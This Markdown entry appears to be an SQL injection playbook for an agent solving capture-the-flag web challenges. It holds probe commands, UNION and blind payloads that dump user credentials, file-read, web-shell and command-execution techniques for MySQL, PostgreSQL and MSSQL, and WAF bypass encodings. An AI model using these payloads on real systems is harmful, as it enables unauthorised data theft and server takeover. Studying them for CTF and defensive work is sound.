---
id: web/sqli
title: SQL Injection Detection & Exploitation
domain: web
tags: [sqli, sql, sqlite, mysql, postgres, mssql, oracle, blind, union, error, waf]
triggers: [sql, sqli, injection, select, sqlite, mysql, postgres, order by, union, quote, syntax error]
summary: Systematic SQLi confirmation across MySQL/PostgreSQL/SQLite/MSSQL/Oracle, blind extraction, and file/command escalation.
---
# SQL Injection Detection & Exploitation

## 1. Confirm Injection Point
Test each parameter (GET/POST/JSON/cookie/header) with a baseline and a single-quote probe:
```bash
curl -sk "$T/item?id=1" -o artifacts/base.txt
curl -sk "$T/item?id=1%27" -o artifacts/quote.txt
diff <(wc -c < artifacts/base.txt) <(wc -c < artifacts/quote.txt)
```
Signals: SQL syntax error, 500, changed body length, missing record, timing shift.
Boolean pair: `1 AND 1=1` vs `1 AND 1=2` (URL-encode spaces as `%20`/`+`). If filtering blocks spaces, use `/**/`, `%09`, `%0a`, or parentheses.

## 2. Determine DBMS
- Error text / functions: `version()`, `@@version`, `sqlite_version()`, `pg_sleep(2)`, `SLEEP(2)`, `DBMS_PIPE.RECEIVE_MESSAGE`.
- Integer vs string context: close with `'`, `"`, `')`, or numeric `1 AND 1=1`.
- Column count via `ORDER BY n` or `UNION SELECT NULL,NULL,...`.

## 3. Exploitation Paths
**Union-based (fastest)** — find visible columns, then extract schema:
```sql
UNION SELECT 1,table_name,3 FROM information_schema.tables-- -
UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
UNION SELECT 1,group_concat(username||':'||password),3 FROM users-- -
```
SQLite: `sqlite_master` (`SELECT sql FROM sqlite_master`), no `information_schema`.
MySQL: `LOAD_FILE('/etc/passwd')`, `INTO OUTFILE '/var/www/html/s.php'` (needs FILE priv + secure_file_priv), `UPDATEXML`/`EXTRACTVALUE` error extraction.
PostgreSQL: `pg_read_file('/etc/passwd')`, `COPY ... TO PROGRAM 'id'` (superuser), `dblink`/`lo_import`.
MSSQL: `xp_cmdshell`, `OPENROWSET`, error-based `CONVERT(int, @@version)`.

**Blind boolean/time** — when output is not reflected:
```sql
' AND SUBSTR((SELECT password FROM users LIMIT 1),1,1)='a'-- -
' AND (SELECT CASE WHEN (condition) THEN pg_sleep(2) ELSE pg_sleep(0) END)-- -
```
Use Python for automated binary search; keep requests sequential and small to avoid rate limits. Save the extracted data to `facts.jsonl`.

## 4. Second-Order & ORM Pitfalls
- Check `ORDER BY`/`LIMIT` parameters, JSON fields, and headers (`X-Forwarded-For` logged into SQL).
- ORM endpoints may be injectable via raw filters (`filter[where]`, `sort`, `fields`).
- Stacked queries only work on some drivers; test `; SELECT 1` separately.

## 5. WAF Bypass (if 403/blocked)
- Alternate encodings: URL double-encode, `+`, `%0b`, `%0c`, comments `/**/`, mixed case, inline `/*!50000UNION*/`.
- Replace `=` with `LIKE`, `AND` with `&&`, `OR` with `||`, `UNION SELECT` with `UNION%0aSELECT`.
- Split keywords with comments (`UN/**/ION`) or use `CHAR()`/`CONCAT()` equivalents.

## 6. Escalation to Flag
- Dump credential tables and crack MD5/SHA1 hashes locally (dictionary from challenge hints / small wordlist).
- Check file read (`/flag`, `/app/flag`, env via `LOAD_FILE('/proc/self/environ')`) and DB-stored flags.
- If admin access obtained, enumerate hidden admin routes for additional flags.

## Pitfalls
- Always keep a baseline response; a generic 200 page can hide blind SQLi.
- Do not assume MySQL — test the DBMS-specific sleep/version function first.
- Record exact injection payload and extracted value with `episodes.log:L<n>` evidence for `submit_result`.
